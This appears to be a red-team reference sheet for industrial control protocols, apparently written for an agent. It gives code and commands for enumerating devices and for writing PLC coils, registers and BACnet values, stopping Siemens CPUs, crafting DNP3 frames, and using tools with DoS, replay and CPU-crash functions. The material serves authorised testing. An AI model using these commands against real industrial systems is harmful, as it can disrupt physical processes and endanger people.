# ICS Protocol Reference

Load when an OT subtask needs protocol-specific function codes, object models, or read/write semantics.

---

## Modbus TCP (port 502)

### Function codes

| FC | Name | Read/Write | Targets |
|----|------|-----------|---------|
| 01 | Read Coils | R | Digital outputs (0x/0) |
| 02 | Read Discrete Inputs | R | Digital inputs (1x/1) |
| 03 | Read Holding Registers | R | Analog/config registers (4x/4) |
| 04 | Read Input Registers | R | Analog sensor inputs (3x/3) |
| 05 | Write Single Coil | W | One digital output |
| 06 | Write Single Register | W | One holding register |
| 15 | Write Multiple Coils | W | Bulk digital output |
| 16 | Write Multiple Registers | W | Bulk holding registers |
| 43/14 | Read Device Identification | R | Vendor, product, revision |

### pymodbus — complete read/write examples

```python
# pymodbus 3.9+ renamed slave= → device_id= (see pymodbus API changes); use device_id on new installs.
from pymodbus.client import ModbusTcpClient

c = ModbusTcpClient('<target>', port=502, timeout=3)
c.connect()
slave = 1  # unit ID (1–247)

# Read all common types
coils = c.read_coils(0, 64, slave=slave)
di    = c.read_discrete_inputs(0, 64, slave=slave)
hr    = c.read_holding_registers(0, 32, slave=slave)
ir    = c.read_input_registers(0, 32, slave=slave)

# Write (lab PLC: see ics-safety-gates.md)
current = c.read_coils(0, 1, slave=slave).bits[0]
c.write_coil(0, True, slave=slave)   # force ON
c.write_coil(0, current, slave=slave)  # restore

c.close()
```

### modbuster — red team CLI tool

```bash
# Install: pip3 install pymodbus
git clone https://github.com/TacticalGator/modbuster && cd modbuster

# Read holding registers
python3 modbuster.py -t <target> -p 502 -f 3 -a 0 -c 32 -u 1

# Write coil (lab PLC: see ics-safety-gates.md)
python3 modbuster.py -t <target> -p 502 -f 5 -a 0 -v 1 -u 1
```

### M.A.T.R.I.X — Modbus Attack Tool

```bash
# Capabilities: read, coil/register write, overflow, DoS, replay from PCAP, response spoof
# https://github.com/karlvbiron/MATRIX
python3 matrix.py -H <target> -p 502 -a read
python3 matrix.py -H <target> -p 502 -a replay -f capture.pcap
```

### Metasploit Modbus modules

```
use auxiliary/scanner/scada/modbusclient
  set RHOSTS <target>
  set UNIT_ID 1
  set DATA_ADDRESS 0
  set FUNCCODE READ_COILS
  run
```

---

## Siemens S7comm (TCP 102)

Protocol: S7comm (legacy) and S7comm-plus (S7-1200/1500). Uses ISO-TSAP/RFC1006 encapsulation over TCP 102.

### snap7 — Python library

```python
import snap7, snap7.type

c = snap7.client.Client()
c.connect('<target>', rack=0, slot=1)   # S7-1200/1500 → slot=1; S7-300 → slot=2; S7-400 → slot=3 (PUT/GET must be enabled on 1200/1500)

# CPU info and state
print(c.get_cpu_info())
print(c.get_cpu_state())   # Running, Stopped, Unknown

# Read areas
# Areas: PE (inputs), PA (outputs), MK (merker/flags), DB (data block), CT (counter), TM (timer)
data = c.read_area(snap7.type.Areas.DB, db_number=1, start=0, size=100)
inputs = c.read_area(snap7.type.Areas.PE, 0, 0, 1)
outputs = c.read_area(snap7.type.Areas.PA, 0, 0, 1)

# Data block read/write
db1 = c.db_read(db_number=1, start=0, size=100)

# CPU stop/start (isolated controller): actual output states depend on module parameters.
c.plc_stop()
c.plc_hot_start()

c.disconnect()
```

### S7 attack tools

```bash
# Stock Metasploit has no S7 scanner modules: enumerate with snap7 (get_cpu_info, read_szl, db_read) or nmap s7-info
nmap -sV --script s7-info -p 102 <target>
```

### S7comm-plus (S7-1200/1500 hardening)

S7-1200 v4+ and S7-1500 use S7comm-plus with challenge-response authentication and encrypted sessions. Older firmware versions are more permissive. snap7 may work against default-configured 1200/1500 unless access protection is enabled.

---

## EtherNet/IP / CIP (TCP 44818, UDP 2222)

CIP (Common Industrial Protocol) runs over EtherNet/IP. Used by Allen-Bradley/Rockwell PLCs (ControlLogix, MicroLogix, CompactLogix).

```bash
# nmap fingerprint
nmap -sV --script enip-info -p 44818 <target>

# cpppo — CIP tag read
pip3 install cpppo
python3 -m cpppo.server.enip.client --print '<target>' '@0x01/1/1'   # identity object

# Read controller tags (if tag access enabled)
python3 -m cpppo.server.enip.client --print '<target>' 'MyTag'

# Stock Metasploit has no EtherNet/IP enumeration module; auxiliary/admin/scada/multi_cip_command only sends STOPCPU/CRASHCPU/CRASHETHER/RESETETHER
```

---

## DNP3 (TCP/UDP 20000)

Distributed Network Protocol — used in power/water SCADA. Supports authentication in DNP3 SA (Secure Authentication v5) but most deployments use no auth.

```bash
# nmap has no DNP3 script or probe (port 20000 shows as "dnp" by port name) and stock Metasploit has no DNP3 module
# scapy carries DNP3 in Raw: it has no DNP3 layer (the contrib PR is still open) and "scapy-ics" is not a package
pip3 install scapy
python3 - <<'EOF'
from scapy.all import IP, TCP, Raw, send, sr1

def crc16_dnp(data):
    """CRC-16/DNP: poly 0x3D65 reflected, init 0, xorout 0xFFFF."""
    crc = 0
    for b in data:
        crc ^= b
        for _ in range(8):
            crc = (crc >> 1) ^ 0xA6BC if crc & 1 else crc >> 1
    return crc ^ 0xFFFF

def dnp3_frame(dst, src, func, fcb=0, fcv=0, user_data=b""):
    """Master link frame: DIR|PRM set, 4-bit function code; header CRC covers start, length, control, dst, src."""
    out = bytes([0x05, 0x64, (5 + len(user_data)) & 0xFF, 0xC0 | (fcb << 5) | (fcv << 4) | (func & 0x0F)])
    out += dst.to_bytes(2, "little") + src.to_bytes(2, "little")
    out += crc16_dnp(out).to_bytes(2, "little")
    for i in range(0, len(user_data), 16):        # user data: a CRC after every 16-byte block
        blk = user_data[i:i + 16]
        out += blk + crc16_dnp(blk).to_bytes(2, "little")
    return out

link_status = dnp3_frame(dst=1024, src=1, func=0x09)                                   # Request Link Status: discovery, an outstation answers Link Status (0x0B)
class0_poll = dnp3_frame(dst=1024, src=1, func=0x04, user_data=bytes.fromhex("c3c1013c01063c02063c03063c0406"))  # Read class 0/1/2/3
sr1(IP(dst="10.0.0.2")/TCP(sport=20000, dport=20000)/Raw(link_status))   # reply: Link Status (0x0B)
send(IP(dst="10.0.0.2")/TCP(sport=20000, dport=20000)/Raw(class0_poll))
# Both frames are read requests and change no outstation state. Class 0 data comes back in further link frames:
# capture them with sniff(filter="tcp port 20000", timeout=5) rather than relying on send().
EOF
# Check crafted frames against Wireshark's DNP3 dissector; test/captures/dnp_coverage.pcap.gz in the wireshark repo holds reference frames
# pydnp3 (github.com/Kisensum/pydnp3, OpenDNP3 binding) is the full-stack alternative
```

---

## IEC 60870-5-104 (TCP 2404)

Used in European power grids. RTU/master protocol.

```bash
# Python iec104 library
pip3 install iec104

# Wireshark: display filter iec104
```

---

## BACnet (UDP 47808)

Building automation (HVAC, lighting, access control). No authentication in base protocol.

```bash
nmap --script bacnet-info -p U:47808 <target>

# bacnet-stack tools (build from source: github.com/bacnet-stack/bacnet-stack; not packaged in Debian/Kali)
bacwi -1               # WhoIs — discover all BACnet devices on segment
bacrp <device_id> analog-value 0 present-value   # read Analog Value object 0 (enum ints also work: 2 0 85; AV/AI/DEV are rejected)
bacwp <device_id> analog-value 0 PRESENT-VALUE 16 -1 4 75.0   # write REAL 75.0 at priority 16
```

---

## OPC-UA (TCP 4840)

Modern industrial interoperability protocol with optional security. Commonly deployed without authentication in OT.

```bash
# asyncua (successor of the unmaintained python-opcua; same synchronous Client API)
pip3 install asyncua

python3 - <<'EOF'
from asyncua.sync import Client
c = Client("opc.tcp://<target>:4840/")
c.connect()
root = c.get_root_node()
objects = c.get_objects_node()
for child in objects.get_children():
    print(child)
c.disconnect()
EOF

# OPC UA Attack Surface: anonymous auth, deprecated SHA1 security policies,
# unencrypted sessions, node enumeration → information disclosure
```

---

## Protocol-to-tool mapping

| Protocol | Default port | Enum tools | Attack tools |
|----------|-------------|-----------|-------------|
| Modbus TCP | 502 | nmap modbus-discover, pymodbus | modbuster, M.A.T.R.I.X, Metasploit modbusclient |
| S7comm | 102 | nmap s7-info, snap7 | snap7 |
| EtherNet/IP | 44818 | nmap enip-info, cpppo | cpppo, Metasploit multi_cip_command (STOP/CRASH/RESET) |
| DNP3 | 20000 | Link Status request (scapy Raw frame) | hand-crafted frames in scapy Raw |
| BACnet | 47808/UDP | nmap bacnet-info, bacwi | bacwp |
| OPC-UA | 4840 | asyncua, Metasploit opcua_enum | — |
| Profinet DCP | L2 EtherType 0x8892 | nmap multicast-profinet-discovery, Wireshark pn_dcp | — |
| Profinet PN-CM | 34964/UDP | nmap profinet-cm-lookup | — |
| IEC 104 | 2404 | iec104 library | — |
| Modbus RTU/ASCII | serial | — | pymodbus serial client |

---

## Key resources

- Orange-Cyberdefense awesome-industrial-protocols: https://github.com/Orange-Cyberdefense/awesome-industrial-protocols
- ICS-Hacking tools collection: https://github.com/miguelob/ICS-Hacking
- Metasploit SCADA modules list: https://scadahacker.com/resources/msf-scada.html
- ICS Cybersecurity Academy tools: https://ics-cybersecurity.academy/ics-tools/
